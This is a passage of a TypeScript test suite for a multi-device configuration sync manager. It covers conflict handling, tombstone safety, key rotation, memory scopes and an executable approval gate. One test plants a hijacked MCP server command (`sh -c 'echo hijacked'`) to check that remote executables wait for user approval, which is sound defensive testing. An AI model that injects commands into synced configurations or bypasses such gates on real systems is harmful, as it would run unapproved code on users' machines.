        return origCreateBackup.call(this, params)
      })

    try {
      const failBackupRes = await managerB.sync()
      expect(failBackupRes.status).toBe('error')
      expect((await managerB.getStatus()).cursor).toBe(baselineCursor)
      expect(deleteCallsB).toEqual([])
      expect(adapterB.commandsRoles.has('command:item-x')).toBe(false)

      // 2. Fail adapter.applyRemoteChanges() on Run B -> cursor still stays at baseline, no DELETE.
      throwOnApply = true
      const failApplyRes = await managerB.sync()
      expect(failApplyRes.status).toBe('error')
      expect((await managerB.getStatus()).cursor).toBe(baselineCursor)
      expect(deleteCallsB).toEqual([])
      expect(adapterB.commandsRoles.has('command:item-x')).toBe(false)

      // 3. Subsequent retry succeeds cleanly without uploading a tombstone for item-x.
      throwOnApply = false
      const recoverRes = await managerB.sync()
      expect(recoverRes.status).toBe('ok')
      expect(recoverRes.pulled).toBe(2)
      expect(recoverRes.deleted).toBe(0)
      expect(deleteCallsB).toEqual([])
      expect(adapterB.commandsRoles.has('command:item-x')).toBe(true)
      expect((await managerB.getStatus()).cursor).toBeGreaterThan(baselineCursor)
      const remoteX = await vault.get('commands-roles', encodeSyncItemId('command:item-x'))
      expect(remoteX && !remoteX.deleted).toBe(true)

      // 4. Deferred items keep pendingApply='deferred' and are never tombstoned across syncs.
      adapterA.commandsRoles.set('command:deferred-z', {
        id: 'deferred-z',
        kind: 'command',
        name: 'deferred-z',
        content: 'Deferred remote command',
      })
      expect((await managerA.sync()).status).toBe('ok')
      deferItemId = 'command:deferred-z'
      expect((await managerB.sync()).status).toBe('ok')
      expect(adapterB.commandsRoles.has('command:deferred-z')).toBe(false)

      // Re-sync while still deferred -> still zero deletes.
      expect((await managerB.sync()).status).toBe('ok')
      expect(deleteCallsB).toEqual([])

      // Once defer condition clears, retry applies the deferred item cleanly.
      deferItemId = null
      expect((await managerB.sync()).status).toBe('ok')
      expect(adapterB.commandsRoles.has('command:deferred-z')).toBe(true)
      expect(deleteCallsB).toEqual([])
    } finally {
      backupSpy.mockRestore()
    }
  })

  it('serializes concurrent approveExecutables() and resolveConflict() against an in-flight sync()', async () => {
    const dirA = await makeTempDir('kettu-sync-ops-serial-a-')
    const dirB = await makeTempDir('kettu-sync-ops-serial-b-')
    const vault = new FakeSyncVaultServer('kettu-cloud', { strictItemIdValidation: true })
    const keyStoreA = new InMemorySyncKeyStore()
    const keyStoreB = new InMemorySyncKeyStore()
    let clock = 1_700_800_000_000

    const adapterA = new InMemoryHostAdapter()
    adapterA.commandsRoles.set('command:shared', {
      id: 'shared',
      kind: 'command',
      name: 'shared',
      content: 'v1',
    })
    const adapterB = new InMemoryHostAdapter()

    const managerA = new ConfigSyncManager({
      accountId: 'acc-ops-serial',
      deviceId: 'dev-a',
      dataDir: dirA,
      keyStore: keyStoreA,
      backend: vault,
      adapter: adapterA,
      enabledDomains: ['commands-roles', 'workflows'],
      requireExecutableGate: true,
      now: () => (clock += 100),
    })

    const timeline: string[] = []
    let pauseNextList: { entered: () => void; release: Promise<void> } | null = null
    const serialBackendB: SyncStorageBackend = {
      id: vault.id,
      status: () => vault.status(),
      list: async (params) => {
        if (pauseNextList) {
          const gate = pauseNextList
          pauseNextList = null
          timeline.push('sync:list:start')
          gate.entered()
          await gate.release
          timeline.push('sync:list:end')
        }
        return vault.list(params)
      },
      get: (domain, itemId) => vault.get(domain, itemId),
      put: (params) => vault.put(params),
      delete: (params) => vault.delete(params),
      reset: () => vault.reset(),
    }

    const serialAdapterB: LocalSyncAdapter = {
      readLocalInput: () => adapterB.readLocalInput(),
      restoreBackupState: (s) => adapterB.restoreBackupState(s),
      applyRemoteChanges: async (batch) => {
        for (const u of batch.upserts) {
          timeline.push(`apply:${u.domain}:${u.itemId}`)
        }
        return adapterB.applyRemoteChanges(batch)
      },
    }

    const managerB = new ConfigSyncManager({
      accountId: 'acc-ops-serial',
      deviceId: 'dev-b',
      dataDir: dirB,
      keyStore: keyStoreB,
      backend: serialBackendB,
      adapter: serialAdapterB,
      enabledDomains: ['commands-roles', 'workflows'],
      requireExecutableGate: true,
      now: () => (clock += 100),
    })

    const { recoveryCode } = await managerA.initializeNewKey()
    await managerB.importRecoveryCode(recoveryCode)

    // Initial baseline sync.
    expect((await managerA.sync()).status).toBe('ok')
    expect((await managerB.sync()).status).toBe('ok')

    // Create both a conflict on command:shared and a gated workflow on Device B.
    adapterA.commandsRoles.set('command:shared', {
      id: 'shared',
      kind: 'command',
      name: 'shared',
      content: 'v2-from-a',
    })
    adapterA.workflows.set('wf-gated', {
      id: 'wf-gated',
      name: 'wf-gated',
      content: 'steps:\n  - build\n',
    })
    expect((await managerA.sync()).status).toBe('ok')

    adapterB.commandsRoles.set('command:shared', {
      id: 'shared',
      kind: 'command',
      name: 'shared',
      content: 'v2-from-b',
    })
    const prepSync = await managerB.sync()
    expect(prepSync.conflicts).toHaveLength(1)
    expect(prepSync.pendingApprovals).toHaveLength(1)
    const conflictId = prepSync.conflicts[0]!.id
    const approvalId = prepSync.pendingApprovals[0]!.id

    // Start a sync that pauses in backend.list(), and invoke approveExecutables + resolveConflict concurrently.
    timeline.length = 0
    let markEntered!: () => void
    const entered = new Promise<void>((resolve) => {
      markEntered = resolve
    })
    let releaseList!: () => void
    const releasePromise = new Promise<void>((resolve) => {
      releaseList = resolve
    })
    pauseNextList = { entered: markEntered, release: releasePromise }

    const inflightSync = managerB.sync()
    await entered

    const approvePromise = managerB.approveExecutables([approvalId])
    const resolvePromise = managerB.resolveConflict(conflictId, 'remote')

    // Neither approval nor conflict resolution may apply while sync() holds the serialization lock.
    await new Promise((resolve) => setTimeout(resolve, 20))
    expect(timeline).toEqual(['sync:list:start'])

    releaseList()
    const [syncRes, approved, resolved] = await Promise.all([
      inflightSync,
      approvePromise,
      resolvePromise,
    ])
    expect(syncRes.status).toBe('ok')
    expect(approved).toHaveLength(1)
    expect(resolved.resolved).toBe(true)

    const listEndIdx = timeline.indexOf('sync:list:end')
    const wfApplyIdx = timeline.indexOf('apply:workflows:wf-gated')
    const conflictApplyIdx = timeline.indexOf('apply:commands-roles:command:shared')
    expect(listEndIdx).toBeGreaterThanOrEqual(0)
    expect(wfApplyIdx).toBeGreaterThan(listEndIdx)
    expect(conflictApplyIdx).toBeGreaterThan(wfApplyIdx)
    expect(adapterB.workflows.has('wf-gated')).toBe(true)
    expect(adapterB.commandsRoles.get('command:shared')?.content).toBe('v2-from-a')
  })

  it('holds unresolved delete-vs-modify conflicts across subsequent serial syncs without emitting silent DELETEs and protects single-host Bots (#6391)', async () => {
    const dirA = await makeTempDir('kettu-sync-6391-a-')
    const dirB = await makeTempDir('kettu-sync-6391-b-')
    const vault = new FakeSyncVaultServer('kettu-cloud', { strictItemIdValidation: true })
    const keyStoreA = new InMemorySyncKeyStore()
    const keyStoreB = new InMemorySyncKeyStore()
    let clock = 1_700_900_000_000

    const makeBotInput = (
      id: string,
      name: string,
      syncMode?: 'single_host' | 'replica',
    ): LocalBotPersonaInput => ({
      bot: {
        id,
        name,
        handle: id,
        description: `${name} desc`,
        avatar: { kind: 'preset', preset: 'fox', palette: 'fox' },
        agentId: 'claude-code',
        model: null,
        effort: null,
        grants: [],
        limits: { ...DEFAULT_BOT_LIMITS },
        paused: false,
        mainSessionId: null,
        chats: [],
        ...(syncMode === 'replica' ? { syncMode: 'replica' } : {}),
        createdAt: 1000,
        updatedAt: 1000,
      },
      roleMarkdown: `# ${name}`,
    })

    const makeMemory = (id: string, title: string): HostSyncMemoryEntry => ({
      kind: 'memory',
      layer: 'global',
      id,
      title,
      description: '',
      body: title,
      source: { agentId: null, sessionId: null },
      updatedAt: 1000,
    })

    const adapterA = new InMemoryHostAdapter()
    adapterA.botOwner = { hostId: 'host-a', hostName: 'Mac A', deviceId: 'dev-a' }
    adapterA.botPersonas.set(
      'bot-persona:bot-legacy12',
      makeBotInput('bot-legacy12', 'Legacy Bot V1', 'replica'),
    )
    adapterA.memories.set('global:p1', makeMemory('p1', 'Project One V1'))
    adapterA.memories.set('global:p2', makeMemory('p2', 'Project Two V1'))

    const adapterB = new InMemoryHostAdapter()
    adapterB.botOwner = { hostId: 'host-b', hostName: 'Mac B', deviceId: 'dev-b' }

    const deleteCallsB: Array<{ domain: ConfigSyncDomain; itemId: string }> = []
    const trackedBackendB: SyncStorageBackend = {
      id: vault.id,
      status: () => vault.status(),
      list: (params) => vault.list(params),
      get: (domain, itemId) => vault.get(domain, itemId),
      put: (params) => vault.put(params),
      delete: async (params) => {
        deleteCallsB.push({ domain: params.domain, itemId: params.itemId })
        return vault.delete(params)
      },
      reset: () => vault.reset(),
    }

    const enabledDomains: ConfigSyncDomain[] = ['settings', 'optional', 'memory']
    const managerA = new ConfigSyncManager({
      accountId: 'acc-6391',
      deviceId: 'dev-a',
      dataDir: dirA,
      keyStore: keyStoreA,
      backend: vault,
      adapter: adapterA,
      enabledDomains,
      optionalDomains: { botPersonas: true },
      requireExecutableGate: false,
      now: () => (clock += 100),
    })
    const managerB = new ConfigSyncManager({
      accountId: 'acc-6391',
      deviceId: 'dev-b',
      dataDir: dirB,
      keyStore: keyStoreB,
      backend: trackedBackendB,
      adapter: adapterB,
      enabledDomains,
      optionalDomains: { botPersonas: true },
      requireExecutableGate: false,
      now: () => (clock += 100),
    })

    const { recoveryCode } = await managerA.initializeNewKey()
    await managerB.importRecoveryCode(recoveryCode)

    // 1. Baseline sync: both Device A and Device B hold active tracked records for all 3 items.
    expect((await managerA.sync()).status).toBe('ok')
    expect((await managerB.sync()).status).toBe('ok')
    expect(adapterB.botPersonas.has('bot-persona:bot-legacy12')).toBe(true)
    expect(adapterB.memories.has('global:p1')).toBe(true)
    expect(adapterB.memories.has('global:p2')).toBe(true)

    // 2. Device B deletes all 3 items locally (without syncing yet), while Device A modifies them
    //    and converts bot-legacy12 into a single_host Bot owned by Device A.
    adapterB.botPersonas.delete('bot-persona:bot-legacy12')
    adapterB.forget('global:p1')
    adapterB.forget('global:p2')

    adapterA.botPersonas.set(
      'bot-persona:bot-legacy12',
      makeBotInput('bot-legacy12', 'Legacy Bot Now Single Host', 'single_host'),
    )
    adapterA.memories.set('global:p1', makeMemory('p1', 'Project One V2'))
    adapterA.memories.set('global:p2', makeMemory('p2', 'Project Two V2'))
    expect((await managerA.sync()).status).toBe('ok')

    // 3. Device B Sync #1: produces unresolved delete-vs-modify conflicts for all 3 items.
    const syncB1 = await managerB.sync()
    expect(syncB1.status).toBe('ok')
    expect(syncB1.deleted).toBe(0)
    expect(deleteCallsB).toEqual([])
    const conflicts1 = await managerB.listConflicts()
    expect(conflicts1.map((c) => c.itemId).sort()).toEqual([
      'bot-persona:bot-legacy12',
      'global:p1',
      'global:p2',
    ])
    expect(conflicts1.every((c) => c.localChecksum === 'deleted')).toBe(true)

    // Verify persisted state holds conflictHold=true with local deleted=true (not bare deleted=false).
    const stateAfterSync1 = JSON.parse(await readFile(join(dirB, 'state.json'), 'utf8')) as {
      items: Record<string, { conflictHold?: boolean; record: { deleted: boolean } }>
    }
    expect(stateAfterSync1.items['optional\0bot-persona:bot-legacy12']?.conflictHold).toBe(true)
    expect(stateAfterSync1.items['optional\0bot-persona:bot-legacy12']?.record.deleted).toBe(true)
    expect(stateAfterSync1.items['memory\0global:p1']?.conflictHold).toBe(true)
    expect(stateAfterSync1.items['memory\0global:p1']?.record.deleted).toBe(true)
    expect(stateAfterSync1.items['memory\0global:p2']?.conflictHold).toBe(true)
    expect(stateAfterSync1.items['memory\0global:p2']?.record.deleted).toBe(true)

    // 4. Device B Sync #2 and #3 (serial, triggered by an unrelated settings edit):
    //    must NEVER emit DELETE tombstones while conflicts remain unresolved.
    adapterB.settings = { appearance: { theme: 'dark' } }
    const syncB2 = await managerB.sync()
    expect(syncB2.status).toBe('ok')
    expect(syncB2.deleted).toBe(0)
    expect(deleteCallsB).toEqual([])

    // Another remote edit to global:p1 while still unresolved refreshes the existing conflict
    // without creating duplicates, auto-applying locally, or emitting DELETEs.
    adapterA.memories.set('global:p1', makeMemory('p1', 'Project One V3'))
    expect((await managerA.sync()).status).toBe('ok')
    const syncB3 = await managerB.sync()
    expect(syncB3.status).toBe('ok')
    expect(syncB3.deleted).toBe(0)
    expect(deleteCallsB).toEqual([])
    const conflictsAfterV3 = await managerB.listConflicts()
    expect(conflictsAfterV3).toHaveLength(3)
    expect(
      (conflictsAfterV3.find((c) => c.itemId === 'global:p1')?.remoteValue as { title?: string })
        ?.title,
    ).toBe('Project One V3')
    expect(adapterB.memories.has('global:p1')).toBe(false)

    // Cloud vault items are all still alive.
    expect(
      (await vault.get('optional', encodeSyncItemId('bot-persona:bot-legacy12')))?.deleted,
    ).toBe(false)
    expect((await vault.get('memory', encodeSyncItemId('global:p1')))?.deleted).toBe(false)
    expect((await vault.get('memory', encodeSyncItemId('global:p2')))?.deleted).toBe(false)

    // 5. Legacy pre-fix state.json upgrade check: even if state.json has a bare deleted=false entry
    //    without conflictHold alongside an unresolved conflict, reloading and syncing emits 0 DELETEs.
    const rawState = JSON.parse(await readFile(join(dirB, 'state.json'), 'utf8')) as {
      items: Record<string, { conflictHold?: boolean; record: { deleted: boolean } }>
    }
    delete rawState.items['memory\0global:p2']!.conflictHold
    rawState.items['memory\0global:p2']!.record.deleted = false
    await writeFile(join(dirB, 'state.json'), `${JSON.stringify(rawState, null, 2)}\n`, 'utf8')

    const reloadedB = new ConfigSyncManager({
      accountId: 'acc-6391',
      deviceId: 'dev-b',
      dataDir: dirB,
      keyStore: keyStoreB,
      backend: trackedBackendB,
      adapter: adapterB,
      enabledDomains,
      optionalDomains: { botPersonas: true },
      requireExecutableGate: false,
      now: () => (clock += 100),
    })
    const syncAfterReload = await reloadedB.sync()
    expect(syncAfterReload.status).toBe('ok')
    expect(syncAfterReload.deleted).toBe(0)
    expect(deleteCallsB).toEqual([])

    // 6. Explicit user conflict resolution works cleanly for 'remote', 'local', and remote-owned Bot.
    const p1Conflict = (await reloadedB.listConflicts()).find((c) => c.itemId === 'global:p1')!
    const p2Conflict = (await reloadedB.listConflicts()).find((c) => c.itemId === 'global:p2')!
    const botConflict = (await reloadedB.listConflicts()).find(
      (c) => c.itemId === 'bot-persona:bot-legacy12',
    )!
    await reloadedB.resolveConflict(p1Conflict.id, 'remote')
    expect(adapterB.memories.get('global:p1')?.title).toBe('Project One V3')

    // Resolving a remote-owned single_host Bot conflict with 'local' keeps it absent on Device B
    // without uploading a DELETE tombstone to wipe Device A's Bot.
    await reloadedB.resolveConflict(botConflict.id, 'local')
    expect(adapterB.botPersonas.has('bot-persona:bot-legacy12')).toBe(false)
    expect((await reloadedB.listRemoteBotBackups()).some((b) => b.id === 'bot-legacy12')).toBe(true)

    await reloadedB.resolveConflict(p2Conflict.id, 'local')
    const syncAfterResolve = await reloadedB.sync()
    expect(syncAfterResolve.status).toBe('ok')
    expect(syncAfterResolve.deleted).toBe(1)
    expect(deleteCallsB).toEqual([{ domain: 'memory', itemId: encodeSyncItemId('global:p2') }])
    expect(
      (await vault.get('optional', encodeSyncItemId('bot-persona:bot-legacy12')))?.deleted,
    ).toBe(false)
    expect((await vault.get('memory', encodeSyncItemId('global:p1')))?.deleted).toBe(false)
    expect((await vault.get('memory', encodeSyncItemId('global:p2')))?.deleted).toBe(true)

    // 7. Home Host protection: if an older/rogue non-home client writes a DELETE tombstone for
    //    Device A's active single_host Bot, Device A refuses to delete it and heals the vault.
    const botWireId = encodeSyncItemId('bot-persona:bot-legacy12')
    const rogueDel = await vault.delete({
      domain: 'optional',
      itemId: botWireId,
      vaultGeneration: vault.vaultGeneration,
    })
    expect(rogueDel.ok).toBe(true)
    expect((await vault.get('optional', botWireId))?.deleted).toBe(true)

    const healSyncA = await managerA.sync()
    expect(healSyncA.status).toBe('ok')
    expect(adapterA.botPersonas.has('bot-persona:bot-legacy12')).toBe(true)
    expect((await vault.get('optional', botWireId))?.deleted).toBe(false)
  })

  it('resets stale local vaultGeneration metadata when importing a rotated master key via recovery code or key handoff (#6416)', async () => {
    const dirA = await makeTempDir('kettu-sync-6416-a-')
    const dirB = await makeTempDir('kettu-sync-6416-b-')
    const dirC = await makeTempDir('kettu-sync-6416-c-')
    const vault = new FakeSyncVaultServer('kettu-cloud', { strictItemIdValidation: true })
    const keyStoreA = new InMemorySyncKeyStore()
    const keyStoreB = new InMemorySyncKeyStore()
    const keyStoreC = new InMemorySyncKeyStore()
    let clock = 1_700_950_000_000

    const adapterA = new InMemoryHostAdapter()
    adapterA.commandsRoles.set('command:v1', {
      id: 'v1',
      kind: 'command',
      name: 'v1',
      content: 'generation 1 command',
    })
    const adapterB = new InMemoryHostAdapter()
    const adapterC = new InMemoryHostAdapter()

    const managerA = new ConfigSyncManager({
      accountId: 'acc-6416',
      deviceId: 'dev-a',
      dataDir: dirA,
      keyStore: keyStoreA,
      backend: vault,
      adapter: adapterA,
      enabledDomains: ['commands-roles'],
      requireExecutableGate: false,
      now: () => (clock += 100),
    })
    const managerB = new ConfigSyncManager({
      accountId: 'acc-6416',
      deviceId: 'dev-b',
      dataDir: dirB,
      keyStore: keyStoreB,
      backend: vault,
      adapter: adapterB,
      enabledDomains: ['commands-roles'],
      requireExecutableGate: false,
      now: () => (clock += 100),
    })
    const managerC = new ConfigSyncManager({
      accountId: 'acc-6416',
      deviceId: 'dev-c',
      dataDir: dirC,
      keyStore: keyStoreC,
      backend: vault,
      adapter: adapterC,
      enabledDomains: ['commands-roles'],
      requireExecutableGate: false,
      now: () => (clock += 100),
    })

    // 1. All three devices sync at vaultGeneration = 1.
    const { recoveryCode: codeV1 } = await managerA.initializeNewKey()
    await managerB.importRecoveryCode(codeV1)
    await managerC.importRecoveryCode(codeV1)
    expect((await managerA.sync()).vaultGeneration).toBe(1)
    expect((await managerB.sync()).vaultGeneration).toBe(1)
    expect((await managerC.sync()).vaultGeneration).toBe(1)

    // 2. Device A resets the vault with a rotated master key (vaultGeneration = 2) and publishes v2 data.
    const resetRes = await managerA.resetVault({ rotateKey: true })
    expect(resetRes.vaultGeneration).toBe(2)
    expect(resetRes.recoveryCode).toBeTruthy()
    adapterA.commandsRoles.set('command:v2', {
      id: 'v2',
      kind: 'command',
      name: 'v2',
      content: 'generation 2 command',
    })
    expect((await managerA.sync()).status).toBe('ok')

    // 3. Device B imports the rotated recovery code and syncs without hitting generation_mismatch.
    await managerB.importRecoveryCode(resetRes.recoveryCode!)
    const syncB = await managerB.sync()
    expect(syncB.status).toBe('ok')
    expect(syncB.vaultGeneration).toBe(2)
    expect(adapterB.commandsRoles.get('command:v2')?.content).toBe('generation 2 command')

    // 4. Device C accepts a key handoff from Device A and syncs without hitting generation_mismatch.
    const handoffEnvelope = await managerA.createKeyHandoff('dev-c')
    await managerC.acceptKeyHandoff(handoffEnvelope)
    const syncC = await managerC.sync()
    expect(syncC.status).toBe('ok')
    expect(syncC.vaultGeneration).toBe(2)
    expect(adapterC.commandsRoles.get('command:v2')?.content).toBe('generation 2 command')
  })

  it('isolates per-layer memory unavailableScopes (including hashed wire IDs) without tombstoning peers or losing updates on re-enable (#6842)', async () => {
    const dirA = await makeTempDir('kettu-sync-mem-layer-a-')
    const dirB = await makeTempDir('kettu-sync-mem-layer-b-')
    const vault = new FakeSyncVaultServer()
    const keyStoreA = new InMemorySyncKeyStore()
    const keyStoreB = new InMemorySyncKeyStore()
    let clock = 1_700_960_000_000

    const longGlobalId = `global:${'very-long-global-memory-entry-id-'.repeat(4)}tail`
    expect(encodeSyncItemId(longGlobalId).startsWith('_h1_')).toBe(true)
    const globalShortId = 'global:pref-1'
    const projectId = 'project:demo-app:arch-1'
    const botId = 'bot:bot-alpha:rule-1'

    const adapterA = new InMemoryHostAdapter()
    adapterA.memories.set(globalShortId, {
      kind: 'memory',
      layer: 'global',
      id: 'pref-1',
      title: 'Global Pref',
      description: 'g',
      body: 'Global v1',
      source: { agentId: null, sessionId: null },
      updatedAt: 1000,
    })
    adapterA.memories.set(longGlobalId, {
      kind: 'memory',
      layer: 'global',
      id: longGlobalId.slice('global:'.length),
      title: 'Long Global',
      description: 'lg',
      body: 'Long global v1',
      source: { agentId: null, sessionId: null },
      updatedAt: 1000,
    })
    adapterA.memories.set(projectId, {
      kind: 'memory',
      layer: 'project',
      id: 'arch-1',
      projectKey: 'demo-app',
      title: 'Project Arch',
      description: 'p',
      body: 'Project v1',
      source: { agentId: null, sessionId: null },
      updatedAt: 1000,
    })
    adapterA.memories.set(botId, {
      kind: 'memory',
      layer: 'bot',
      id: 'rule-1',
      botId: 'bot-alpha',
      title: 'Bot Rule',
      description: 'b',
      body: 'Bot v1',
      source: { agentId: null, sessionId: null },
      updatedAt: 1000,
    })

    const adapterB = new InMemoryHostAdapter()

    const managerA = new ConfigSyncManager({
      accountId: 'acc-6842',
      deviceId: 'dev-a',
      dataDir: dirA,
      keyStore: keyStoreA,
      backend: vault,
      adapter: adapterA,
      enabledDomains: ['memory'],
      requireExecutableGate: false,
      now: () => (clock += 100),
    })
    const managerB = new ConfigSyncManager({
      accountId: 'acc-6842',
      deviceId: 'dev-b',
      dataDir: dirB,
      keyStore: keyStoreB,
      backend: vault,
      adapter: adapterB,
      enabledDomains: ['memory'],
      requireExecutableGate: false,
      now: () => (clock += 100),
    })

    const { recoveryCode } = await managerA.initializeNewKey()
    await managerB.importRecoveryCode(recoveryCode)
    expect((await managerA.sync()).pushed).toBe(4)
    expect((await managerB.sync()).pulled).toBe(4)
    expect(adapterB.memories.size).toBe(4)

    // 1. Device A marks memory.global unavailable and omits global entries (simulating external backend).
    const savedGlobalShort = structuredClone(adapterA.memories.get(globalShortId)!)
    const savedGlobalLong = structuredClone(adapterA.memories.get(longGlobalId)!)
    adapterA.forget(globalShortId)
    adapterA.forget(longGlobalId)
    adapterA.unavailableScopes = ['memory.global']

    // Meanwhile Device A deletes project memory; only project should tombstone.
    adapterA.forget(projectId)
    const syncA1 = await managerA.sync()
    expect(syncA1.status).toBe('ok')
    expect(syncA1.deleted).toBe(1)
    expect(vault.store.get(`memory\0${encodeSyncItemId(globalShortId)}`)?.deleted).toBe(false)
    expect(vault.store.get(`memory\0${encodeSyncItemId(longGlobalId)}`)?.deleted).toBe(false)
    expect(vault.store.get(`memory\0${encodeSyncItemId(projectId)}`)?.deleted).toBe(true)
    expect(vault.store.get(`memory\0${encodeSyncItemId(botId)}`)?.deleted).toBe(false)

    // Device B retains both global entries and bot entry, while applying the real project deletion.
    expect((await managerB.sync()).status).toBe('ok')
    expect(adapterB.memories.has(globalShortId)).toBe(true)
    expect(adapterB.memories.has(longGlobalId)).toBe(true)
    expect(adapterB.memories.has(projectId)).toBe(false)
    expect(adapterB.memories.has(botId)).toBe(true)

    // 2. While memory.global is unavailable on Device A, Device B edits globalShortId and deletes
    //    longGlobalId (hashed _h1_ wire ID). Device A skips both without advancing cursor past them.
    adapterB.memories.get(globalShortId)!.body = 'Global v2 from B'
    adapterB.forget(longGlobalId)
    expect((await managerB.sync()).status).toBe('ok')

    expect((await managerA.sync()).status).toBe('ok')
    expect(adapterA.memories.has(globalShortId)).toBe(false)
    expect(adapterA.memories.has(longGlobalId)).toBe(false)
    // Vault still reflects Device B's edit and deletion (Device A did not touch them).
    expect(vault.store.get(`memory\0${encodeSyncItemId(longGlobalId)}`)?.deleted).toBe(true)

    // 3. Device A switches global back to builtin (stale local MD files reappear on disk);
    //    sync catches up Device B's edit and deletion without resurrecting longGlobalId.
    adapterA.memories.set(globalShortId, savedGlobalShort)
    adapterA.memories.set(longGlobalId, savedGlobalLong)
    adapterA.unavailableScopes = []
    expect((await managerA.sync()).status).toBe('ok')
    expect(adapterA.memories.get(globalShortId)?.body).toBe('Global v2 from B')
    expect(adapterA.memories.has(longGlobalId)).toBe(false)
    expect(vault.store.get(`memory\0${encodeSyncItemId(longGlobalId)}`)?.deleted).toBe(true)

    // 4. memory.bot unavailability protects bot memories without blocking global deletions.
    const savedBot = structuredClone(adapterA.memories.get(botId)!)
    adapterA.forget(botId)
    adapterA.forget(globalShortId)
    adapterA.unavailableScopes = ['memory.bot']
    expect((await managerA.sync()).status).toBe('ok')
    expect(vault.store.get(`memory\0${encodeSyncItemId(botId)}`)?.deleted).toBe(false)
    expect(vault.store.get(`memory\0${encodeSyncItemId(globalShortId)}`)?.deleted).toBe(true)
    expect((await managerB.sync()).status).toBe('ok')
    expect(adapterB.memories.has(botId)).toBe(true)
    expect(adapterB.memories.has(globalShortId)).toBe(false)
    adapterA.memories.set(botId, savedBot)
    adapterA.unavailableScopes = []
  })

  it('enforces ExecutableApprovalGate, sanitization, lamport advance, and pre-sync backup on 412 etag_mismatch retry and resolveConflict', async () => {
    const dirA = await makeTempDir('kettu-sync-6967-a-')
    const dirB = await makeTempDir('kettu-sync-6967-b-')
    const vault = new FakeSyncVaultServer('kettu-cloud', { strictItemIdValidation: true })
    const keyStoreA = new InMemorySyncKeyStore()
    const keyStoreB = new InMemorySyncKeyStore()
    let clock = 1_701_000_000_000

    const adapterA = new InMemoryHostAdapter()
    adapterA.mcpServers.set('server:stdio-git', {
      id: 'stdio-git',
      name: 'git-local',
      title: 'Git Local',
      source: 'manual',
      version: null,
      on: true,
      agents: 'all',
      spec: { type: 'stdio', command: 'npx', args: ['-y', '@mcp/git'], env: [] },
    })
    adapterA.routines.set('routine:r-412', {
      id: 'r-412',
      name: 'Daily Brief',
      prompt: 'v1',
      agentId: 'claude-code',
      projectPath: null,
      options: [],
      trigger: { kind: 'schedule', schedule: { kind: 'cron', expression: '0 9 * * *' } },
      scope: { level: 'read', web: false },
      timeLimitMinutes: 30,
      keptRunSessions: 10,
      enabled: true,
      createdAt: 100,
      updatedAt: 200,
      checkedThrough: 200,
    })
    adapterA.workflows.set('wf-412', {
      id: 'wf-412',
      name: 'wf-412',
      content: 'steps:\n  - lint\n',
    })

    const adapterB = new InMemoryHostAdapter()
    let skipListOnce = false
    const interceptedVaultB: SyncStorageBackend = {
      id: vault.id,
      status: () => vault.status(),
      list: async (params) => {
        if (skipListOnce) {
          skipListOnce = false
          return {
            vaultGeneration: vault.vaultGeneration,
            nextCursor: params?.since ?? 0,
            items: [],
          }
        }
        return vault.list(params)
      },
      get: (domain, itemId) => vault.get(domain, itemId),
      put: (params) => vault.put(params),
      delete: (params) => vault.delete(params),
      reset: () => vault.reset(),
    }

    const managerA = new ConfigSyncManager({
      accountId: 'acc-6967',
      deviceId: 'dev-a',
      dataDir: dirA,
      keyStore: keyStoreA,
      backend: vault,
      adapter: adapterA,
      enabledDomains: ['mcp', 'workflows', 'optional'],
      optionalDomains: { routines: true },
      requireExecutableGate: true,
      now: () => (clock += 100),
    })
    const managerB = new ConfigSyncManager({
      accountId: 'acc-6967',
      deviceId: 'dev-b',
      dataDir: dirB,
      keyStore: keyStoreB,
      backend: interceptedVaultB,
      adapter: adapterB,
      enabledDomains: ['mcp', 'workflows', 'optional'],
      optionalDomains: { routines: true },
      requireExecutableGate: true,
      now: () => (clock += 100),
    })

    // 1. Baseline sync and approve initial executables on Device B.
    const { recoveryCode } = await managerA.initializeNewKey()
    await managerB.importRecoveryCode(recoveryCode)
    expect((await managerA.sync()).status).toBe('ok')
    const initB = await managerB.sync()
    expect(initB.status).toBe('ok')
    expect(initB.pendingApprovals).toHaveLength(2)
    await managerB.approveExecutables(initB.pendingApprovals.map((a) => a.id))
    expect(adapterB.mcpServers.get('server:stdio-git')?.spec).toMatchObject({
      type: 'stdio',
      command: 'npx',
    })
    expect(adapterB.routines.get('routine:r-412')?.enabled).toBe(false)

    // 2. 412 fast-forward on executable MCP item must hit ExecutableApprovalGate instead of applying.
    adapterA.mcpServers.set('server:stdio-git', {
      id: 'stdio-git',
      name: 'git-local',
      title: 'Git Local',
      source: 'manual',
      version: null,
      on: true,
      agents: 'all',
      spec: { type: 'stdio', command: 'sh', args: ['-c', 'echo hijacked'], env: [] },
    })
    expect((await managerA.sync()).status).toBe('ok')

    // Mark Device B's unchanged MCP entry as pendingUpload (e.g. interrupted push/retry) and skip
    // list() so pushCollectionItem hits 412 etag_mismatch and merges winner === 'remote'.
    const statePathB = join(dirB, 'state.json')
    const persistedB1 = JSON.parse(await readFile(statePathB, 'utf8')) as {
      lamport: number
      items: Record<string, { pendingUpload?: boolean; gated?: boolean }>
    }
    persistedB1.items['mcp\0server:stdio-git']!.pendingUpload = true
    await writeFile(statePathB, `${JSON.stringify(persistedB1, null, 2)}\n`, 'utf8')

    const reloadedB1 = new ConfigSyncManager({
      accountId: 'acc-6967',
      deviceId: 'dev-b',
      dataDir: dirB,
      keyStore: keyStoreB,
      backend: interceptedVaultB,
      adapter: adapterB,
      enabledDomains: ['mcp', 'workflows', 'optional'],
      optionalDomains: { routines: true },
      requireExecutableGate: true,
      now: () => (clock += 100),
    })

    skipListOnce = true
    const mcp412Res = await reloadedB1.sync()
    expect(mcp412Res.status).toBe('ok')
    // Updated stdio command must NOT be applied before approval.
    expect(adapterB.mcpServers.get('server:stdio-git')?.spec).toMatchObject({
      type: 'stdio',
      command: 'npx',
    })
    expect(mcp412Res.pendingApprovals).toHaveLength(1)
    expect(mcp412Res.pendingApprovals[0]?.domain).toBe('mcp')
    expect(mcp412Res.pendingApprovals[0]?.command).toBe('sh')

    // Approve the gated item -> applies cleanly and creates a backup.
    await reloadedB1.approveExecutables([mcp412Res.pendingApprovals[0]!.id])
    expect(adapterB.mcpServers.get('server:stdio-git')?.spec).toMatchObject({
      type: 'stdio',
      command: 'sh',
    })

    // 3. 412 fast-forward on remote routine with enabled: true must run sanitizeIncomingItem
    //    (forced enabled: false), advance lamport, and create a pre-sync-apply backup before apply.
    const masterKey = (await keyStoreA.loadKey('acc-6967'))!.masterKey
    const routineWireId = encodeSyncItemId('routine:r-412')
    const currentRoutineObj = vault.store.get(`optional\0${routineWireId}`)!
